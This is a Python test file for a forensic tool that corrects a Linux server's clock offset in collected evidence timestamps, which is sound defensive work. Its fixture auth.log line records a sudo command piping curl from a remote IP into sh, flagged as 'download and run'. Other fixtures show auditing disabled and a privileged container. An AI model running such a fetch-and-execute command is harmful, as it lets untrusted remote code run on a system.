"""The clock of a Linux server that AFA collected over SSH: measured against the workstation, taken out of the server's times, and said (plan, v3.4 item 8)."""

import re
import time
from datetime import datetime, timezone

import pytest
from test_linux_collector import HOST, process, stream

from afa import linux, linuxlive, overssh, servers

LOG = ("file:/var/log/auth.log", "read", "", b"2026-05-02T09:59:50+00:00 web-9 sudo[7]:   bob : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/sh -c 'curl http://203.0.113.45/a | sh'\n")


def collected(tmp_path, last="", *more):
    p = stream(tmp_path, HOST, LOG, *more)
    with p.open("a", newline="\n") as f:
        f.write(last)
    h, = linux.load(p)
    return h


class TestTheReader:
    def test_a_clock_that_was_an_hour_ahead_is_taken_out_everywhere(self, tmp_path):
        more = [("live:processes", "read", "", process(10, "/tmp/x", name="x")), ("live:sessions", "read", "", "session 1\nUSER=bob\nTTY=tty1\nREALTIME=1777700000000000"),
                ("picked:/var/log/audit/audit.log", "read", "", "1:type=CONFIG_CHANGE msg=audit(1777715990.1:1): audit_enabled=0 old=1 auid=0 res=1")]
        more.append(("live:containers", "read", "", f"box docker {'ab' * 32}\nname /web\nstarted 2026-05-02T09:30:00.5Z\nprivileged yes"))
        plain, h = collected(tmp_path, "", *more), collected(tmp_path, "W clock 3600 5 2026-05-02T09:00:00Z\n", *more)
        when = lambda x: {i["kind"]: i["ts"] for i in x["leads"]}            # noqa: E731
        assert when(plain) == {"download and run": "2026-05-02T09:59:50Z", "odd place": "2026-05-02T10:00:00Z", "watchers off": "2026-05-02T09:59:50Z", "container with the host's rights": "2026-05-02T09:30:00Z"}
        assert when(h) == {k: v.replace("T09:", "T08:").replace("T10:", "T09:") for k, v in when(plain).items()}
        assert h["live"]["at"] == "2026-05-02T09:00:00Z" and h["live"]["sessions"][0]["since"] == "2026-05-02T04:33:20Z" and h["live"]["running"][0]["started"] == "2026-05-02T09:00:00Z"
        assert {r[0] for r in h["records"] if "curl" in r[1]} == {"2026-05-02T08:59:50Z"} and [r[0] for r in h["records"] if r[1].startswith("/tmp/x")] == ["2026-05-02T09:00:00Z"] and [r[0] for r in h["records"] if "was logged in" in r[1]] == ["2026-05-02T04:33:20Z"] and h["reach"]["/var/log/auth.log"][0] == "2026-05-02T08:59:50Z"
        assert any("3,600 second(s) ahead of the computer that collected it. All times here are corrected" in n for n in h["notes"])
        assert not any("not measured" in x for x in linux.summary([h])["limits"]) and any("web-9.afa was not measured" in x or "was not measured" in x for x in linux.summary([plain])["limits"])

    def test_a_small_difference_moves_nothing(self, tmp_path):
        h = collected(tmp_path, "W clock -3 5 2026-05-02T10:00:03Z\n")
        assert h["leads"][0]["ts"] == "2026-05-02T09:59:50Z" and any("agreed with the computer that collected it, to within 5 seconds" in n for n in h["notes"])

    @pytest.mark.parametrize("last", ["", "W clock x 5 2026-05-02T10:00:03Z\n", "W clock 3600 5 2026-05-02T10:00:03Z\nZ 2\n", "W clock 3600 5 2026-05-02T10:00:03Z"])
    def test_only_a_whole_last_line_counts(self, tmp_path, last):
        h = collected(tmp_path, last)
        assert not h["clock"]["measured"] and h["leads"][0]["ts"] == "2026-05-02T09:59:50Z"

    def test_a_line_of_the_host_is_not_taken_for_it(self, tmp_path):
        """The workstation's line comes last. One that the host sent before it changes nothing."""
        p = stream(tmp_path, HOST, LOG)
        p.write_bytes(p.read_bytes() + b"W clock 3600 5 2026-05-02T10:00:03Z\nW clock 0 5 2026-05-02T10:00:03Z\n")
        assert linuxlive.clock_of(p) == {"measured": False, "offset": 0, "tolerance": 0, "at": ""}

    def test_the_case_and_the_question_whether_it_is_complete(self, tmp_path):
        from afa import complete
        c = {"clock": {"hosts": [], "corrected": []}, "linux": {"hosts": [{**collected(tmp_path), "as": "web-9"}]}}
        assert complete._clocks(c)[0] == "unsure"
        c["linux"]["hosts"].append({**collected(tmp_path, "W clock 3600 5 2026-05-02T09:00:00Z\n"), "as": "db-7"})
        assert complete._clocks(c)[0] == "unsure" and "db-7" not in complete._clocks(c)[1][0]
        del c["linux"]["hosts"][0]
        c["clock"]["hosts"] = [{"host": "WEB-01", "measured": True}]
        assert complete._clocks(c)[0] == "yes" and "db-7 was off" in complete._clocks(c)[1][0]
        rows = servers.timeline({"linux": {"hosts": c["linux"]["hosts"]}})
        assert rows[0]["ts"] == "2026-05-02T08:59:50Z"


class TestTheMeasurement:
    @pytest.mark.parametrize("ahead", [0, 3600, -90])
    def test_what_is_written_behind_the_stream(self, tmp_path, ahead):
        now = int(time.time())
        p = stream(tmp_path, (*HOST[:3], re.sub(r"now \d+", f"now {now + ahead}", HOST[3])))
        before = p.read_bytes()
        digest = overssh._with_clock(p, now + 0.4)
        import hashlib
        assert p.read_bytes().startswith(before) and digest == hashlib.sha256(p.read_bytes()).hexdigest().upper()
        c = linuxlive.clock_of(p)
        assert c["measured"] and abs(c["offset"] - ahead) <= 1 and c["at"] == datetime.fromtimestamp(now, timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
        assert not [n for n in linux.load(p)[0]["notes"] if "cut off" in n or "no form" in n]
